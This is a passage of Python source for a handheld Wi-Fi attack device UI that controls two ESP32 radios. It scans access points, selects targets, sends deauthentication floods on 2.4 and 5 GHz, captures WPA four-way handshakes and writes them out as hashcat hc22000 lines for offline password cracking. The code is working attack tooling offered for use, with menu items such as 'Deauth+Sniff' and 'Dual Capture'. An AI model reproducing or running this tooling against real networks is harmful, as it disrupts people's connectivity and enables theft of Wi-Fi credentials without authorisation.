        anonce           = binascii.hexlify(body1[17:49]).decode()
        body2            = _get_eapol_body(eapol2)
        mic              = binascii.hexlify(_extract_mic(body2)).decode()
        if mic == "0"*32: return "err:MIC is zeros"
        eapol_len = 4 + int.from_bytes(body2[2:4],"big")
        body2_z = bytearray(body2[:eapol_len]); body2_z[81:97] = b'\x00'*16
        eapol_hex = binascii.hexlify(bytes(body2_z)).decode()
        hc_line = f"WPA*02*{mic}*{ap_mac}*{client_mac}*{essid_hex}*{anonce}*{eapol_hex}*00"
        hc_path = os.path.join(capture_dir, os.path.basename(dump_path).replace(".dump",".hc22000"))
        with open(hc_path,"w") as f: f.write(hc_line+"\n")
        return hc_path
    except Exception as e: return f"err:parse({e})"

def convert_dump_to_hc22000(dump_path):
    try:
        with open(dump_path) as f:
            raw_lines = [l.strip() for l in f if l.strip() and not l.startswith("#")]
    except Exception as e: return f"err:read({e})"
    dump_lines = [l for l in raw_lines if l.startswith("DUMP|")]
    frames = _parse_dump_lines(dump_lines)
    beacon = frames["beacon"]; eapol1 = frames["eapol"].get(1); eapol2 = frames["eapol"].get(2)
    if not beacon: return "err:no beacon"
    if not eapol1 or not eapol2: return "err:missing EAPOL 1 or 2"
    try:
        ap_mac           = _parse_mac_hex(beacon, 16)
        essid, essid_hex = _extract_essid_from_beacon(beacon)
        client_mac       = _parse_mac_hex(eapol2, 10)
        body1            = _get_eapol_body(eapol1)
        anonce           = binascii.hexlify(body1[17:49]).decode()
        body2            = _get_eapol_body(eapol2)
        mic              = binascii.hexlify(_extract_mic(body2)).decode()
        if mic == "0"*32: return "err:MIC is zeros"
        eapol_len = 4 + int.from_bytes(body2[2:4],"big")
        body2_z = bytearray(body2[:eapol_len]); body2_z[81:97] = b'\x00'*16
        eapol_hex = binascii.hexlify(bytes(body2_z)).decode()
        hc_line = f"WPA*02*{mic}*{ap_mac}*{client_mac}*{essid_hex}*{anonce}*{eapol_hex}*00"
        os.makedirs(CAPTURE_SAVE_DIR, exist_ok=True)
        hc_path = os.path.join(CAPTURE_SAVE_DIR, os.path.basename(dump_path).replace(".dump",".hc22000"))
        with open(hc_path,"w") as f: f.write(hc_line+"\n")
        return hc_path
    except Exception as e: return f"err:parse({e})"

# ── Live screen — C5 only ─────────────────────────────────────────────────────
def screen_live(title="RUNNING"):
    global _band_5g_active
    buf = ["~ Starting..."]; _dump_ssid = ""; _capture_count = 0
    _band_5g_active = True
    draw(buf + ["~ KEY3=stop"], title=title)
    _stop = False
    while not _stop:
        btn = get_btn_nowait()
        if btn == "KEY2": send_raw("STOP"); _band_5g_active = False; return "exit"
        if btn == "KEY3": send_raw("STOP"); _stop = True; break
        try:
            while not _stop:
                line = _rx_queue.get_nowait()
                if "=== 4 EAPOL" in line:
                    buf.append("~ got handshake!")
                    draw(buf[-4:]+["~ collecting..."], title=title)
                    dump_lines = []
                    deadline = time.time() + 8.0
                    while time.time() < deadline:
                        try:
                            dline = _rx_queue.get(timeout=0.3)
                            if dline.startswith("DUMP|"):
                                dump_lines.append(dline)
                                if dline == "DUMP|END": break
                        except queue.Empty:
                            if dump_lines: break
                    if not dump_lines:
                        send_raw("DUMP"); deadline = time.time() + 8.0
                        while time.time() < deadline:
                            try:
                                dline = _rx_queue.get(timeout=0.3)
                                if dline.startswith("DUMP|"):
                                    dump_lines.append(dline)
                                    if dline == "DUMP|END": break
                            except queue.Empty:
                                if dump_lines: break
                    draw(buf[-4:]+["~ saving..."], title=title)
                    path = _save_dump_lines(dump_lines, _dump_ssid or "capture")
                    if path.startswith("err:"):
                        buf.append(f"! {path[4:][:14]}")
                    else:
                        _capture_count += 1; buf.append("+ saved!")
                        hc = convert_dump_to_hc22000(path)
                        buf.append("+ hc22000 ok!" if not hc.startswith("err:") else f"! conv:{hc[4:][:10]}")
                        send_raw("STOP"); _stop = True; break
                elif line.startswith("DUMP|"): pass
                elif line.startswith("SSID:"): _dump_ssid = line[5:].strip(); buf.append(f"@ {_dump_ssid[:14]}")
                elif "Waiting for EAPOL" in line: buf.append("~ wait EAPOL...")
                elif "Timeout sniff" in line: buf.append("~ timeout")
                elif line.startswith("==="):
                    clean = line.replace("=","").strip()
                    if clean: buf.append(f"~ {clean[:14]}")
        except queue.Empty: pass
        draw(buf[-5:]+["~ KEY3=stop"], title=title)
        time.sleep(0.1)
    _band_5g_active = False
    time.sleep(0.3)
    while get_btn_nowait() is not None: time.sleep(0.05)
    if _capture_count > 0:
        draw([f"+ {_capture_count} capture(s)!",f"@ {(_dump_ssid or 'capture')[:16]}",
              "~ hc22000 saved","~ check Captures","---","~ KEY3=back"], title="DONE")
    else:
        draw(buf[-3:]+["~ stopped","---","~ KEY3=back"], title=title)
    wait_btn("KEY1","KEY2","KEY3")
    return "stopped"

# ── helpers shared by live screens ───────────────────────────────────────────
def _parse_ap_block(line, state):
    low = line.lower()
    if "ssid:"        in low: state["ssid"]  = line.split(":",1)[1].strip(); return True
    if "bssid (mac):" in low: state["bssid"] = line.split(":",1)[1].strip(); return True
    if "rssi:"        in low: state["rssi"]  = line.split(":",1)[1].strip(); return True
    if "channel:"     in low: state["ch"]    = line.split(":",1)[1].strip(); return True
    if "security:"    in low: state["sec"]   = line.split(":",1)[1].strip(); return True
    return False

def _collect_dump_frames(src_queue, send_dump_fn):
    dump_lines = []
    deadline = time.time() + 8.0
    while time.time() < deadline:
        try:
            dline = src_queue.get(timeout=0.3)
            if dline.startswith("DUMP|"):
                dump_lines.append(dline)
                if dline == "DUMP|END": break
        except queue.Empty:
            if dump_lines: break
    if not dump_lines:
        send_dump_fn()
        deadline = time.time() + 8.0
        while time.time() < deadline:
            try:
                dline = src_queue.get(timeout=0.3)
                if dline.startswith("DUMP|"):
                    dump_lines.append(dline)
                    if dline == "DUMP|END": break
            except queue.Empty:
                if dump_lines: break
    return dump_lines

# ── Live screen — Dual Capture ────────────────────────────────────────────────
def screen_live_dual(title="DUAL CAP"):
    global _band_5g_active, _band_2g_active
    _band_5g_active = True

    c5   = {"ssid":"", "bssid":"", "rssi":"", "ch":"", "sec":"",
            "deauth":0, "eapol":0, "captures":0, "status":"starting"}
    wr   = {"ssid":"", "bssid":"", "rssi":"", "ch":"", "sec":"",
            "deauth":0, "eapol":0, "captures":0, "status":"starting"}
    spinner = ["\\","|","/","-"]; si = 0
    _stop = False

    def _render():
        ssid_str  = (c5["ssid"] or wr["ssid"] or "scanning...")[:16]
        bssid_str = (c5["bssid"] or wr["bssid"] or "")[:17]
        ch_str    = f"ch{c5['ch'] or wr['ch']}" if (c5["ch"] or wr["ch"]) else ""
        rssi_str  = c5["rssi"] or wr["rssi"] or ""
        sp = spinner[si % 4]
        lines = [
            f"@ {ssid_str}",
            f"~ {bssid_str} {ch_str} {rssi_str}"[:18],
            "---",
            f"* C5  da:{c5['deauth']:>4}  ep:{c5['eapol']} {sp}",
            f"* WR  da:{wr['deauth']:>4}  ep:{wr['eapol']} {sp}",
            f"~ C5: {c5['status'][:13]}",
            f"~ WR: {wr['status'][:13]}",
            "---",
            f"~ caps:{c5['captures']+wr['captures']}  KEY3=stop",
        ]
        draw(lines, title=title)

    _render()

    while not _stop:
        btn = get_btn_nowait()
        if btn == "KEY2":
            send_raw("STOP"); wroom_send("STOP")
            _band_5g_active = False; _band_2g_active = False; return "exit"
        if btn == "KEY3":
            send_raw("STOP"); wroom_send("STOP"); _stop = True; break

        try:
            while not _stop:
                line = _rx_queue.get_nowait()
                low  = line.lower()
                if line.startswith("DUMP|"): pass
                elif "access point information" in low: c5["deauth"] += 1
                elif "======" in line: pass
                elif _parse_ap_block(line, c5): pass
                elif "scan start"    in low: c5["status"] = "scanning"
                elif "target bssid"  in low: c5["status"] = "targeted"
                elif "deauth: on"    in low: c5["status"] = "deauthing"
                elif "waiting for eapol" in low: c5["status"] = "wait EAPOL"
                elif "eapol msg"     in low or "eapol #" in low:
                    c5["eapol"] += 1; c5["status"] = f"EAPOL {c5['eapol']}/4"
                elif "timeout sniff" in low: c5["status"] = "timeout"
                elif "=== 4 eapol"   in low or "4 eapol"    in low:
                    c5["status"] = "HANDSHAKE!"
                    c5["eapol"]  = 4
                    draw([f"@ {c5['ssid'][:16]}","* C5 GOT HANDSHAKE!",
                          "~ collecting..."], title=title)
                    dump_lines = _collect_dump_frames(_rx_queue, lambda: send_raw("DUMP"))
                    draw([f"@ {c5['ssid'][:16]}","~ saving C5..."], title=title)
                    path = _save_dump_for_device(dump_lines, c5["ssid"] or "capture", "c5")
                    if path.startswith("err:"):
                        c5["status"] = f"err:{path[4:][:10]}"
                    else:
                        c5["captures"] += 1
                        hc = _hc22000_for_device(path, "c5")
                        c5["status"] = "SAVED! hc ok" if not hc.startswith("err:") else "saved/hc err"
                        send_raw("STOP"); wroom_send("STOP"); _stop = True; break
        except queue.Empty: pass

        try:
            while not _stop:
                wline = _wrx_queue.get_nowait()
                low   = wline.lower()
                if wline.startswith("DUMP|"): pass
                elif "access point information" in low: wr["deauth"] += 1
                elif "======" in wline: pass
                elif _parse_ap_block(wline, wr): pass
                elif "scan start"    in low: wr["status"] = "scanning"
                elif "target bssid"  in low: wr["status"] = "targeted"
                elif "deauth: on"    in low: wr["status"] = "deauthing"
                elif "waiting for eapol" in low: wr["status"] = "wait EAPOL"
                elif "eapol msg"     in low or "eapol #" in low:
                    wr["eapol"] += 1; wr["status"] = f"EAPOL {wr['eapol']}/4"
                elif "timeout" in low: wr["status"] = "timeout"
                elif "=== 4 eapol"   in low or "4 eapol"    in low:
                    wr["status"] = "HANDSHAKE!"
                    wr["eapol"]  = 4
                    draw([f"@ {wr['ssid'][:16]}","* WR GOT HANDSHAKE!",
                          "~ collecting..."], title=title)
                    dump_lines = _collect_dump_frames(_wrx_queue, lambda: wroom_send("DUMP"))
                    draw([f"@ {wr['ssid'][:16]}","~ saving WROOM..."], title=title)
                    path = _save_dump_for_device(dump_lines, wr["ssid"] or "capture", "wroom")
                    if path.startswith("err:"):
                        wr["status"] = f"err:{path[4:][:10]}"
                    else:
                        wr["captures"] += 1
                        hc = _hc22000_for_device(path, "wroom")
                        wr["status"] = "SAVED! hc ok" if not hc.startswith("err:") else "saved/hc err"
                        send_raw("STOP"); wroom_send("STOP"); _stop = True; break
        except queue.Empty: pass

        si += 1
        _render()
        time.sleep(0.1)

    _band_5g_active = False; _band_2g_active = False
    time.sleep(0.3)
    while get_btn_nowait() is not None: time.sleep(0.05)
    total = c5["captures"] + wr["captures"]
    if total > 0:
        draw([f"+ {total} capture(s)!",
              f"~ C5 da:{c5['deauth']} cap:{c5['captures']}",
              f"~ WR da:{wr['deauth']} cap:{wr['captures']}",
              "~ /captures/c5/",
              "~ /captures/wroom/",
              "---","~ KEY3=back"], title="DONE")
    else:
        draw([f"~ C5 da:{c5['deauth']} ep:{c5['eapol']}",
              f"~ WR da:{wr['deauth']} ep:{wr['eapol']}",
              "~ no captures","---","~ KEY3=back"], title=title)
    wait_btn("KEY1","KEY2","KEY3")
    return "stopped"

# ── Deauth-only live screen ───────────────────────────────────────────────────
def screen_live_deauth(title="DEAUTH"):
    global _band_5g_active, _band_2g_active
    _band_5g_active = True

    c5 = {"ssid":"", "bssid":"", "rssi":"", "ch":"", "sec":"", "deauth":0}
    wr = {"ssid":"", "bssid":"", "rssi":"", "ch":"", "sec":"", "deauth":0}
    spinner = ["\\","|","/","-"]; si = 0

    def _render():
        sp    = spinner[si % 4]
        ssid  = (c5["ssid"]  or wr["ssid"]  or "scanning...")[:16]
        bssid = (c5["bssid"] or wr["bssid"] or "")[:17]
        ch    = c5["ch"]   or wr["ch"]   or ""
        rssi  = c5["rssi"] or wr["rssi"] or ""
        sec   = c5["sec"]  or wr["sec"]  or ""
        lines = [f"@ {ssid}"]
        if bssid: lines.append(f"~ {bssid}")
        info = " ".join(filter(None, [f"ch{ch}" if ch else "", rssi, sec[:8] if sec else ""]))
        if info: lines.append(f"~ {info[:18]}")
        lines += [
            "---",
            f"* C5 : {c5['deauth']} {sp}",
            f"* WR : {wr['deauth']} {sp}",
            "---",
            "~ KEY3=stop",
        ]
        draw(lines, title=title)

    _render()

    while True:
        btn = get_btn_nowait()
        if btn == "KEY2":
            send_raw("STOP")
            if _wconnected: wroom_send("STOP")
            _band_5g_active = False; _band_2g_active = False; return "exit"
        if btn == "KEY3":
            send_raw("STOP")
            if _wconnected: wroom_send("STOP")
            break

        changed = False

        try:
            while True:
                line = _rx_queue.get_nowait(); changed = True; low = line.lower()
                if line.startswith("DUMP|"): pass
                elif "access point information" in low: c5["deauth"] += 1
                elif "======" in line: pass
                elif _parse_ap_block(line, c5): pass
        except queue.Empty: pass

        try:
            while True:
                wline = _wrx_queue.get_nowait(); changed = True; low = wline.lower()
                if wline.startswith("DUMP|"): pass
                elif "access point information" in low: wr["deauth"] += 1
                elif "======" in wline: pass
                elif _parse_ap_block(wline, wr): pass
        except queue.Empty: pass

        si += 1
        if changed or si % 5 == 0: _render()
        time.sleep(0.1)

    _band_5g_active = False; _band_2g_active = False
    time.sleep(0.3)
    while get_btn_nowait() is not None: time.sleep(0.05)
    draw([f"* C5  deauth: {c5['deauth']}",
          f"* WR  deauth: {wr['deauth']}",
          f"@ {(c5['ssid'] or wr['ssid'] or 'unknown')[:16]}",
          "~ stopped","---","~ KEY3=back"], title=title)
    wait_btn("KEY1","KEY2","KEY3")
    return "stopped"

# ── Scan All ──────────────────────────────────────────────────────────────────
def screen_scan_all():
    global _last_aps
    start_bg_scan()
    spinner=["\\","|","/","-"]; si=0
    while _scan_running_flag.is_set():
        draw([f"~ Scanning... {spinner[si%4]}","~ C5 is working","---","~ KEY1=cancel"], title="SCAN ALL")
        si+=1
        btn = get_btn_nowait()
        if btn in ("KEY1","KEY3"): return
        try:
            aps = _scan_result_queue.get_nowait()
            if aps: _last_aps = aps
            break
        except queue.Empty: pass
        time.sleep(0.25)
    while True:
        try:
            aps = _scan_result_queue.get_nowait()
            if aps: _last_aps = aps
        except queue.Empty: break
    if not _last_aps:
        draw(["! No APs found","~ Is C5 scanning?","---","~ KEY1=back"], title="SCAN ALL")
        wait_btn("KEY1","KEY2","KEY3"); return
    _show_ap_list(_last_aps, title=f"SCAN ({len(_last_aps)})", allow_select=False)

# ── Band-pair helpers ─────────────────────────────────────────────────────────
def _norm_bssid(b):
    return b.lower().replace(":","").replace("-","").strip()

def _find_band_pair(ap, all_aps):
    bssid_norm = _norm_bssid(ap.get("bssid",""))
    try: ch = int(ap.get("ch","0"))
    except Exception: ch = 0
    this_is_2g = ch <= 14
    partner = None
    for a in all_aps:
        if _norm_bssid(a.get("bssid","")) != bssid_norm: continue
        try: ach = int(a.get("ch","0"))
        except Exception: continue
        a_is_2g = ach <= 14
        if a_is_2g != this_is_2g:
            partner = a; break
    if this_is_2g:
        return ap, partner
    else:
        return partner, ap

def _group_aps(aps):
    seen = {}; order = []
    for ap in aps:
        ssid = ap.get("ssid",""); bssid = ap.get("bssid","?")
        key = ssid if ssid and ssid != "<HIDDEN>" else _norm_bssid(bssid)
        if key not in seen:
            seen[key] = {"ap_2g": None, "ap_5g": None,
                         "ssid": ssid or "<HIDDEN>", "bssid": bssid,
                         "auth": ap.get("auth","?"), "rssi": ap.get("rssi","?")}
            order.append(key)
        try: ch = int(ap.get("ch","0"))
        except Exception: ch = 0
        if ch <= 14:
            if seen[key]["ap_2g"] is None: seen[key]["ap_2g"] = ap
            else:
                try:
                    if int(ap.get("rssi",-99)) > int(seen[key]["ap_2g"].get("rssi",-99)):
                        seen[key]["ap_2g"] = ap
                except Exception: pass
        else:
            if seen[key]["ap_5g"] is None: seen[key]["ap_5g"] = ap
            else:
                try:
                    if int(ap.get("rssi",-99)) > int(seen[key]["ap_5g"].get("rssi",-99)):
                        seen[key]["ap_5g"] = ap
                except Exception: pass
        try:
            if int(ap.get("rssi",-99)) > int(seen[key]["rssi"] if seen[key]["rssi"] != "?" else -99):
                seen[key]["rssi"] = ap.get("rssi","?")
        except Exception: pass
    return [seen[n] for n in order]

def _show_ap_list(aps, title="APs", allow_select=True):
    groups = _group_aps(aps)
    idx=0; offset=0; vis=9
    while True:
        lines=[]
        for i in range(vis):
            ai=offset+i
            if ai>=len(groups): lines.append(""); continue
            g = groups[ai]
            ssid = g["ssid"][:9]; rssi = g["rssi"]
            has_2g = g["ap_2g"] is not None; has_5g = g["ap_5g"] is not None
            if has_2g and has_5g: band = "±"
            elif has_5g:          band = "*"
            else:                 band = "+"
            prefix = "> " if ai==idx else f"{band} "
            if has_2g and has_5g:
                ch_str = f"{g['ap_2g'].get('ch','?')}&{g['ap_5g'].get('ch','?')}"
            elif has_5g: ch_str = g["ap_5g"].get("ch","?")
            else:        ch_str = g["ap_2g"].get("ch","?")
            lines.append(f"{prefix}{ssid} {ch_str}/{rssi}")
        hint="OK=attack" if allow_select else "OK=sel"
        lines.append(f"~ {idx+1}/{len(groups)} {hint}")
        draw(lines, title=title)
        btn=wait_btn("UP","DOWN","OK","KEY1","KEY3")
        if btn=="UP":
            if idx>0: idx-=1
            if idx<offset: offset=idx
        elif btn=="DOWN":
            if idx<len(groups)-1: idx+=1
            if idx>=offset+vis: offset=idx-vis+1
        elif btn=="OK":
            if allow_select: screen_ap_actions(groups[idx])
            else: return groups[idx]
        elif btn in ("KEY1","KEY3"): return None

# ── AP actions ────────────────────────────────────────────────────────────────
def screen_ap_actions(ap):
    global _band_5g_active, _band_2g_active
    ap_2g = ap.get("ap_2g") or (ap if ap.get("ch") and int(ap.get("ch",99))<=14 else None)
    ap_5g = ap.get("ap_5g") or (ap if ap.get("ch") and int(ap.get("ch",0))>14 else None)
    is_dual = ap_2g is not None and ap_5g is not None
    ssid  = ap.get("ssid","?")
    auth  = ap.get("auth") or (ap_2g or ap_5g or {}).get("auth","?")
    bssid_5g = ap_5g.get("bssid","?") if ap_5g else ap.get("bssid","?")
    bssid_2g = ap_2g.get("bssid","?") if ap_2g else ap.get("bssid","?")
    bssid    = bssid_5g
    ch    = ap_5g.get("ch","36") if ap_5g else (ap_2g or ap or {}).get("ch","1")
    ch_2g = ap_2g.get("ch","6")  if ap_2g else "6"
    band_str = "2G+5G" if is_dual else ("5G" if ap_5g else "2G")

    ACTIONS = ["Info","Deauth+Sniff","Deauth Only","Sniff Only","Target SSID","Target BSSID"]
    if _wconnected:
        ACTIONS.insert(0, "Dual Capture")
    idx=0

    while True:
        lines=[f"@ {ssid[:16]}",f"~ {bssid[:17]}",f"~ {band_str} ch:{ch} {auth[:6]}","---"]
        for i,a in enumerate(ACTIONS): lines.append(f"{('> ' if i==idx else '  ')}{a}")
        draw(lines[:8], title="AP ACTION")
        btn=wait_btn("UP","DOWN","OK","KEY1","KEY3")
        if btn=="UP": idx=(idx-1)%len(ACTIONS)
        elif btn=="DOWN": idx=(idx+1)%len(ACTIONS)
        elif btn in ("KEY1","KEY3"): return
        elif btn=="OK":
            if ACTIONS[idx] == "Info":
                info = []
                if ap_2g:
                    info += [
                        "--- 2.4GHz ---",
                        f"MAC: {ap_2g.get('bssid','?')}",
                        f"Ch : {ap_2g.get('ch','?')}",
                        f"RSSI:{ap_2g.get('rssi','?')} dBm",
                        f"Auth:{ap_2g.get('auth','?')}",
                    ]
                if ap_5g:
                    info += [
                        "--- 5GHz ---",
                        f"MAC: {ap_5g.get('bssid','?')}",
                        f"Ch : {ap_5g.get('ch','?')}",
                        f"RSSI:{ap_5g.get('rssi','?')} dBm",
                        f"Auth:{ap_5g.get('auth','?')}",
                    ]
                else:
                    info += ["--- 5GHz ---", "~ no 5G detected"]
                info += [
                    "--- General ---",
                    f"SSID:{ssid[:14]}",
                    f"Band:{band_str}",
                    f"SameMAC:{'yes' if bssid_2g==bssid_5g else 'no'}",
                ]
                scroll = 0
                while True:
                    draw(info[scroll:scroll+7]+["~ UP/DN KEY1=back"], title="AP INFO")
                    b2 = wait_btn("UP","DOWN","KEY1","KEY3")
                    if b2 == "UP" and scroll > 0: scroll -= 1
                    elif b2 == "DOWN" and scroll < len(info)-7: scroll += 1
                    elif b2 in ("KEY1","KEY3"): break
                continue
            ch_info = f"2G:{ch_2g} 5G:{ch}" if is_dual else f"ch:{ch}"
            draw([f"@ {ACTIONS[idx]}",f"~ {ssid[:14]}",f"~ {ch_info}","---","OK=go  KEY1=back"], title="CONFIRM")
            b2=wait_btn("OK","KEY1","KEY3")
            if b2!="OK": continue

            draw(["~ Resetting C5...","~ please wait"], title="PREP")
            send_raw("STOP"); time.sleep(2.0)
            send_raw("TARGET CLEAR"); time.sleep(0.2)
            send_raw("HISTORY CLEAR"); time.sleep(0.2)
            send_raw("BAND ALL"); time.sleep(0.5)
            send_raw("CHAN RESET"); time.sleep(0.5)

            if ACTIONS[idx] == "Dual Capture":
                send_raw(f"SNIFF_TIMEOUT 8000")
                send_raw(f"TARGET BSSID {bssid_5g}"); time.sleep(0.1)
                send_raw(f"CHAN SET {ch}"); time.sleep(0.1)
                send_raw("DEAUTH ON"); send_raw("SNIFF ON"); send_raw("START")
                _band_5g_active = True
                _band_2g_active = True

                draw(["~ Arming WROOM...",
                      f"~ 5G: {bssid_5g[:17]}",
                      f"~ 2G: {bssid_2g[:17]}",
                      f"~ ch 5G:{ch} 2G:{ch_2g}"], title="DUAL CAP")
                ok, msg = wroom_arm_deauth(bssid_2g, ch_2g, ssid, sniff=True)
                if ok:
                    _band_2g_active = True
                    draw([f"+ C5  {bssid_5g[:14]}",
                          f"+ WRM {bssid_2g[:14]}",
                          f"+ {msg}",
                          "~ both capturing!"], title="DUAL CAP")
                else:
                    _band_2g_active = False
                    draw([f"! WROOM: {msg[:16]}","~ C5 solo mode"], title="DUAL CAP")
                time.sleep(0.8)
                screen_live_dual("DUAL CAP")
                send_raw("STOP"); send_raw("TARGET CLEAR")
                if _wconnected: wroom_send("STOP"); wroom_send("TARGET CLEAR")
                _band_5g_active = False; _band_2g_active = False

            elif ACTIONS[idx] == "Deauth+Sniff":
                send_raw(f"SNIFF_TIMEOUT 8000")
                send_raw(f"TARGET BSSID {bssid}"); time.sleep(0.1)
                send_raw(f"CHAN SET {ch}"); time.sleep(0.1)
                send_raw("DEAUTH ON"); send_raw("SNIFF ON"); send_raw("START")
                screen_live("DEAUTH")
                send_raw("STOP"); send_raw("TARGET CLEAR")

            elif ACTIONS[idx] == "Deauth Only":
                send_raw(f"TARGET BSSID {bssid_5g}"); time.sleep(0.1)
                send_raw(f"CHAN SET {ch}"); time.sleep(0.1)
                send_raw("DEAUTH ON"); send_raw("SNIFF OFF"); send_raw("START")
                _band_5g_active = True
                if _wconnected:
                    _band_2g_active = True
                    draw(["~ Arming WROOM...",
                          f"~ 2G: {bssid_2g[:17]}",
                          f"~ ch:{ch_2g}"], title="DEAUTH")
                    ok, msg = wroom_arm_deauth(bssid_2g, ch_2g, ssid)
                    if not ok:
                        _band_2g_active = False
                        draw([f"! WROOM: {msg[:16]}","~ C5 only"], title="DEAUTH")
                        time.sleep(0.8)
                screen_live_deauth("DEAUTH")
                send_raw("STOP"); send_raw("DEAUTH OFF"); send_raw("TARGET CLEAR")
                if _wconnected: wroom_send("STOP"); wroom_send("TARGET CLEAR")
                _band_5g_active = False; _band_2g_active = False

            elif ACTIONS[idx] == "Sniff Only":
                send_raw(f"SNIFF_TIMEOUT 8000")
                send_raw(f"CHAN SET {ch}"); time.sleep(0.1)
                send_raw("DEAUTH OFF"); send_raw("SNIFF ON"); send_raw("START")
                screen_live("SNIFF")
                send_raw("STOP")

            elif ACTIONS[idx] == "Target SSID":
                send_raw("TARGET CLEAR"); send_raw(f"TARGET SSID {ssid}"); time.sleep(0.1)
                send_raw("START")
                screen_live("TARGET")
                send_raw("STOP"); send_raw("TARGET CLEAR")

            elif ACTIONS[idx] == "Target BSSID":
                send_raw(f"SNIFF_TIMEOUT 8000")
                send_raw(f"TARGET BSSID {bssid}"); time.sleep(0.1)
                send_raw(f"CHAN SET {ch}"); time.sleep(0.1)
                send_raw("START")
                screen_live("TARGET")
                send_raw("STOP"); send_raw("TARGET CLEAR")
            continue

# ── Attack / Clear / Band / Status / Settings / Captures ──────────────────────
def screen_attack():
    global _last_aps
    if not _last_aps:
        draw(["! No scan data","~ Run Scan All","~ first","---","~ KEY1=back"], title="ATTACK")
        wait_btn("KEY1","KEY2","KEY3"); return
    _show_ap_list(_last_aps, title="ATTACK", allow_select=True)

def screen_clear_scan():
    global _last_aps
    if not _last_aps:
        draw(["! No scan data","~ Nothing to clear"], title="CLEAR SCAN")
        wait_btn("KEY1","KEY2","KEY3"); return
    draw([f"~ {len(_last_aps)} APs in cache","---","OK=clear  KEY3=back"], title="CLEAR SCAN")
    btn=wait_btn("OK","KEY1","KEY2","KEY3")
    if btn=="OK":
        _last_aps=[]
        try: os.remove(AP_CACHE_FILE)
        except Exception: pass
        draw(["+ Scan cache cleared"], title="CLEAR SCAN"); time.sleep(1)

def screen_band_chan():
    ITEMS=["Set Band","Chan Preset","Reset Chans","Clear Targets"]; idx=0
    while True:
        lines=[f"{('> ' if i==idx else '  ')}{item}" for i,item in enumerate(ITEMS)]+["---","~ KEY1=back"]
        draw(lines, title="BAND/CHAN")
        btn=wait_btn("UP","DOWN","OK","KEY1","KEY3")
        if btn=="UP": idx=(idx-1)%len(ITEMS)
        elif btn=="DOWN": idx=(idx+1)%len(ITEMS)
        elif btn in ("KEY1","KEY3"): return
        elif btn=="OK":
            if idx==0:
                BANDS=["ALL","2G","5G"]; bi=0
                while True:
                    draw([f"> Band: {BANDS[bi]}","~ L/R=change","OK=set  KEY1=back"], title="SET BAND")
                    b2=wait_btn("LEFT","RIGHT","OK","KEY1","KEY3")
                    if b2=="LEFT": bi=(bi-1)%len(BANDS)
                    elif b2=="RIGHT": bi=(bi+1)%len(BANDS)
                    elif b2=="OK": send_raw(f"BAND {BANDS[bi]}"); draw([f"+ Band: {BANDS[bi]}"], title="SET BAND"); time.sleep(1); break
                    else: break
            elif idx==1:
                PRESETS=[("2.4 all","1-13"),("5G all","36,40,44,48,52,56,60,64,100,104,108,112,116,120,124,128,132,136,140,144,149,153,157,161,165"),("2.4 main","1,6,11"),("5G low","36,40,44,48"),("5G high","149,153,157,161,165")]
                pi=0
                while True:
                    name,_=PRESETS[pi]
                    draw([f"> {name}",f"~ {pi+1}/{len(PRESETS)}","UP/DN=pick","OK=set  KEY1=back"], title="CHAN PRESET")
                    b2=wait_btn("UP","DOWN","OK","KEY1","KEY3")
                    if b2=="UP": pi=(pi-1)%len(PRESETS)
                    elif b2=="DOWN": pi=(pi+1)%len(PRESETS)
                    elif b2=="OK": send_raw(f"CHAN SET {PRESETS[pi][1]}"); draw([f"+ {PRESETS[pi][0]}","~ set!"], title="CHAN"); time.sleep(1); break
                    else: break
            elif idx==2: send_raw("CHAN RESET"); draw(["+ Channels reset"], title="CHAN"); time.sleep(1)
            elif idx==3: send_raw("TARGET CLEAR"); draw(["+ Targets cleared"], title="TARGETS"); time.sleep(1)

def screen_status():
    draw(["~ Fetching...","~ please wait"], title="C5 STATUS")
    flush_queue(); send_raw("INFO")
    lines=read_response(first_timeout=8.0, silence=0.5)
    info_lines=[]; in_info=False
    for line in lines:
        if "Info" in line and "===" in line: in_info=True; continue
        if in_info and "===" in line: break
        if in_info and line.strip(): info_lines.append(line.strip())
    if not info_lines:
        draw(["! No response","~ Check wiring","---","~ Is C5 on?"], title="C5 STATUS")
        wait_btn("KEY1","KEY2","KEY3"); return
    KEY_MAP={"scanRunning":"Scan","deauthEnabled":"Deauth","sniffEnabled":"Sniff","wardEnabled":"Ward","bandMode":"Band","targetSSID":"TargSSID","targetBSSID":"TargBSSID","sniffTimeoutMs":"SniffTout","scanInterval":"ScanInt"}
    display=[]
    for line in info_lines:
        if ": " in line:
            k,v=line.split(": ",1); label=KEY_MAP.get(k.strip(),k.strip()[:10]); v=v.strip()
            if v=="ON": display.append(f"+ {label}: ON")
            elif v=="OFF": display.append(f"~ {label}: OFF")
            else: display.append(f"  {label}: {v[:8]}")
    scroll=0
    while True:
        draw(display[scroll:scroll+6]+["~ KEY1=back"], title="C5 STATUS")
        btn=wait_btn("UP","DOWN","KEY1","KEY2","KEY3")
        if btn=="UP" and scroll>0: scroll-=1
        elif btn=="DOWN" and scroll<len(display)-6: scroll+=1
        elif btn in ("KEY1","KEY2","KEY3"): return

def screen_settings(cfg, wroom_cfg):
    ITEMS=["Deauth ON/OFF","Sniff ON/OFF","Start Scan","Stop Scan","Clear Target","Factory Reset","C5 UART Port","WROOM UART Port"]
    idx=0
    while True:
        lines=[f"{('> ' if i==idx else '  ')}{item}" for i,item in enumerate(ITEMS)]+["---","~ KEY1=back"]
        draw(lines, title="SETTINGS")
        btn=wait_btn("UP","DOWN","OK","KEY1","KEY3")
        if btn=="UP": idx=(idx-1)%len(ITEMS)
        elif btn=="DOWN": idx=(idx+1)%len(ITEMS)
        elif btn in ("KEY1","KEY3"): return
        elif btn=="OK":
            if idx==0:
                OPTIONS=["ON","OFF"]; oi=0
                while True:
                    draw([f"> Deauth: {OPTIONS[oi]}","~ L/R=toggle","OK=set  KEY1=back"], title="DEAUTH")
                    b2=wait_btn("LEFT","RIGHT","OK","KEY1","KEY3")
                    if b2 in ("LEFT","RIGHT"): oi^=1
                    elif b2=="OK": send_raw(f"DEAUTH {OPTIONS[oi]}"); draw([f"+ Deauth: {OPTIONS[oi]}"], title="DEAUTH"); time.sleep(1); break
                    else: break
            elif idx==1:
                OPTIONS=["ON","OFF"]; oi=0
                while True:
                    draw([f"> Sniff: {OPTIONS[oi]}","~ L/R=toggle","OK=set  KEY1=back"], title="SNIFF")
                    b2=wait_btn("LEFT","RIGHT","OK","KEY1","KEY3")
                    if b2 in ("LEFT","RIGHT"): oi^=1
